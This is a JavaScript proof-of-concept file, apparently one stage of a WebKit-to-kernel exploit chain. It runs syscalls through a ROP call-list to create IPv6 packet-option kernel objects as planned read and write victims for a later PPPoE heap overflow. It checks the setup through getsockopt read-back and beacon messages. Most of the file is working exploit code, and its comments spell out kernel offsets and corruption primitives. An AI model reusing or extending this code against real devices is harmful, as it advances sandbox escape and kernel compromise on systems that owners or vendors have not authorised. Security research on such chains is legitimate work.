// N1 hybrid WebKit-lane self-test: prove we can create an ip6_pktopts victim (254-zone)
// and that the getsockopt read-back path works UNCORRUPTED from the sandbox. No overflow
// here -- validates the WebKit half before we wire in the PPPoE N1 overflow.
//
// Victims (both non-priv, WebKit-reachable):
//   +0x10  IPV6_PKTINFO (0x2e) buffer  -> future WRITE victim (re-aim low dword + PKTINFO set-reuse)
//   +0x70  IPV6_RTHDR   (0x33) buffer  -> future READ  victim (re-aim low dword + RTHDR getsockopt)
// (HOPOPTS/DSTOPTS at +0x60/+0xb8 are priv_check-gated; RTHDR is the non-priv read slot.)
//
// Syscalls run as a poc_run ROP call-list with fd-forwarding (native_syscall from poc_main is
// dead on the pivot payload -> NATIVE_RETURN_ADDRESS/0x74). poc_main reads result slots + the
// getsockopt output buffers straight from the stage (pure reads work post-pivot).
// Read-only / benign. Back up payload.js to a unique name first.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

const IPPROTO_IPV6 = 41;
const IPV6_PKTINFO = 46; // 0x2e -> pktopts+0x10
const IPV6_RTHDR = 51;   // 0x33 -> pktopts+0x70
const SYS_SOCKET = 0x61;
const SYS_SETSOCKOPT = 0x69;
const SYS_GETSOCKOPT = 0x76;
// AF_INET6 (28), SOCK_DGRAM (2) are chain globals from core.js.

const RTHDR_LEN = 152;      // (ip6r_len+1)*8, ip6r_len=18 -> 254-zone
const RTHDR_MARK = 0xa1;    // sentinel at rthdr offsets >= 8
const PKTINFO_LEN = 20;     // in6_pktinfo: 16B addr + 4B ifindex
const PKTINFO_MARK = 0xb2;  // sentinel in the addr bytes

// result slots (RESULT_OFF + i*8): slot 0 is the always-prepended getpid, so our calls
// start at slot 1: 1 socket, 2 set PKTINFO, 3 set RTHDR, 4 get RTHDR, 5 get PKTINFO
let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const outcap = 0x100;

  const rthdr = malloc(RTHDR_LEN);
  for (let i = 0; i < RTHDR_LEN; i++) write8(rthdr + i, i >= 8 ? RTHDR_MARK : 0);
  write8(rthdr + 1, 18); // ip6r_len
  write8(rthdr + 2, 0);  // ip6r_type = 0
  write8(rthdr + 3, 9);  // ip6r_segleft = len/2 (required or EINVAL)

  const pktinfo = malloc(PKTINFO_LEN);
  for (let i = 0; i < PKTINFO_LEN; i++) write8(pktinfo + i, i < 16 ? PKTINFO_MARK : 0);

  const rtBuf = malloc(outcap);
  const rtLen = malloc(4); write32(rtLen, outcap);
  const piBuf = malloc(outcap);
  const piLen = malloc(4); write32(piLen, outcap);

  st = {
    rtBufOff: rtBuf - backing, rtLenOff: rtLen - backing,
    piBufOff: piBuf - backing, piLenOff: piLen - backing,
  };

  const sock = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
  sock.socket = true;
  // first IPv6 setsockopt also allocates the 0xd0 pktopts container (254-zone) at inpcb+0x120
  const setPi = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_PKTINFO, pktinfo, PKTINFO_LEN]);
  setPi.fd = true;
  const setRt = poc_syscall(SYS_SETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rthdr, RTHDR_LEN]);
  setRt.fd = true;
  const getRt = poc_syscall(SYS_GETSOCKOPT, [0, IPPROTO_IPV6, IPV6_RTHDR, rtBuf, rtLen]);
  getRt.fd = true;
  const getPi = poc_syscall(SYS_GETSOCKOPT, [0, IPPROTO_IPV6, IPV6_PKTINFO, piBuf, piLen]);
  getPi.fd = true;

  return [sock, setPi, setRt, getRt, getPi];
}

function poc_main() {
  if (!st) { beacon('N1PK', 'st missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const u8 = (off) => stage_view.getUint8(off);
  const u32 = (off) => stage_view.getInt32(off, true);

  const fd = slot(1), setPi = slot(2), setRt = slot(3), getRt = slot(4), getPi = slot(5);
  beacon('N1PK', `fd=${fd} setPKTINFO=${setPi} setRTHDR=${setRt} getRTHDR=${getRt} getPKTINFO=${getPi}`);
  flush_beacons();

  const rtLen = u32(st.rtLenOff), rtB8 = u8(st.rtBufOff + 8);
  const piLen = u32(st.piLenOff), piB0 = u8(st.piBufOff);
  beacon('N1PK', `RTHDR roundtrip: outlen=${rtLen} buf[8]=0x${rtB8.toString(16)} (want len=${RTHDR_LEN} mark=0x${RTHDR_MARK.toString(16)})`);
  beacon('N1PK', `PKTINFO roundtrip: outlen=${piLen} buf[0]=0x${piB0.toString(16)} (want len=${PKTINFO_LEN} mark=0x${PKTINFO_MARK.toString(16)})`);
  flush_beacons();

  const rtOk = getRt === 0 && rtLen === RTHDR_LEN && rtB8 === RTHDR_MARK;
  const piOk = getPi === 0 && piLen === PKTINFO_LEN && piB0 === PKTINFO_MARK;
  const ok = fd >= 0 && setPi === 0 && setRt === 0 && rtOk && piOk;
  beacon('N1PK', `VERDICT ${ok ? 'WEBKIT LANE OK — pktopts (254-zone) created + getsockopt read-back works; ready to wire in the N1 overflow' : `INCOMPLETE — rtOk=${rtOk ? 1 : 0} piOk=${piOk ? 1 : 0} (check errnos/optnames above)`}`);
  flush_beacons();
}
